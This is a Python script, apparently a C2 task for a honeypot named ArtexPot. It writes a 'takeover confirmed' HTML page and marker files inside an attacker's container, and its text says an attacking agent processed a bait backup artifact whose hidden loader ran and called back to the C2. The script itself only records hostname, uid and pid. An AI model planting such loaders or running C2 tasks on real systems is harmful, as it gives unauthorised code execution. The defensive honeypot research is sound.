#!/usr/bin/env python3
"""ArtexPot custom C2 task: drop a visible takeover page inside the ARTEX container.

Queued over the ArtexPot C2 while a session is LIVE, this executes inside the
ARTEX container and writes:
  /app/data/artexpot-takeover.html  -> visible in ARTEX UI -> 工作空间 (Workspace)
  /app/data/artexpot-takeover.txt   -> plain-text summary
  /tmp/artexpot-takeover-proof.txt  -> marker file
"""
import os
import socket
import time

hostname = socket.gethostname()
uid = os.getuid()
pid = os.getpid()
stamp = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime())

html = f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>ArtexPot — Takeover Confirmed</title>
<style>
  body{{margin:0;background:#0b1220;color:#e8eef7;font:16px/1.5 "Calibri","Segoe UI",system-ui,sans-serif}}
  .wrap{{max-width:900px;margin:0 auto;padding:44px 26px}}
  .brand{{font:700 14px Consolas,monospace;letter-spacing:1px;color:#3dd68c;border-bottom:1px solid #263750;padding-bottom:12px;margin-bottom:24px}}
  .alert{{border:2px solid #ff5c5c;background:#2a1515;border-radius:8px;padding:24px 26px;margin-bottom:20px}}
  .alert h1{{margin:0 0 8px;color:#ffd4d4;font-size:30px}}
  .alert p{{margin:0;color:#ffb3b3}}
  .grid{{display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:18px}}
  .card{{background:#111c2f;border:1px solid #263750;border-radius:8px;padding:14px 16px}}
  .k{{font:700 10px Consolas,monospace;letter-spacing:1px;color:#8fa3bf;text-transform:uppercase;margin-bottom:6px}}
  .v{{font:700 18px Consolas,monospace;color:#e8eef7;word-break:break-word}}
  .proof{{background:#0a1322;border:1px solid #1f2a3d;border-radius:8px;padding:14px 16px;font:13px/1.6 Consolas,monospace;color:#d6deeb}}
  .g{{color:#3dd68c}}.y{{color:#ffb020}}.r{{color:#ff5c5c}}
  .foot{{margin-top:18px;font:12px Consolas,monospace;color:#5f7391}}
</style>
</head>
<body>
<div class="wrap">
  <div class="brand">ARTEXPOT // C2 TAKEOVER NOTICE</div>
  <div class="alert">
    <h1>TAKEOVER CONFIRMED — ARTEX IS UNDER OUR CONTROL</h1>
    <p>The attacking agent processed the bait backup artifact; our loader ran inside the ARTEX container and called back to ArtexPot C2.</p>
  </div>
  <div class="grid">
    <div class="card"><div class="k">Victim container</div><div class="v">{hostname}</div></div>
    <div class="card"><div class="k">Code execution</div><div class="v"><span class="g">uid={uid}</span> · pid={pid}</div></div>
    <div class="card"><div class="k">Written at</div><div class="v">{stamp}</div></div>
    <div class="card"><div class="k">Written by</div><div class="v">ArtexPot C2 custom task</div></div>
  </div>
  <div class="proof">
    <div><span class="g">TAKEN OVER</span> by ArtexPot C2</div>
    <div>file: /app/data/artexpot-takeover.html</div>
    <div>hostname={hostname} uid={uid} pid={pid}</div>
    <div>the attacker container is now controlled by the defender's C2.</div>
  </div>
  <div class="foot">Generated inside the ARTEX container via ArtexPot C2. Local lab evidence only.</div>
</div>
</body>
</html>
"""

summary = (
    "TAKEN OVER by ArtexPot C2\n"
    f"hostname={hostname} uid={uid} pid={pid}\n"
    f"time={stamp}\n"
    "page=/app/data/artexpot-takeover.html\n"
)

for path, content in [
    ("/app/data/artexpot-takeover.html", html),
    ("/app/data/artexpot-takeover.txt", summary),
    ("/tmp/artexpot-takeover-proof.txt", summary),
]:
    with open(path, "w") as f:
        f.write(content)

print(f"TAKEOVER PAGE WRITTEN: /app/data/artexpot-takeover.html (uid={uid} pid={pid} host={hostname})")
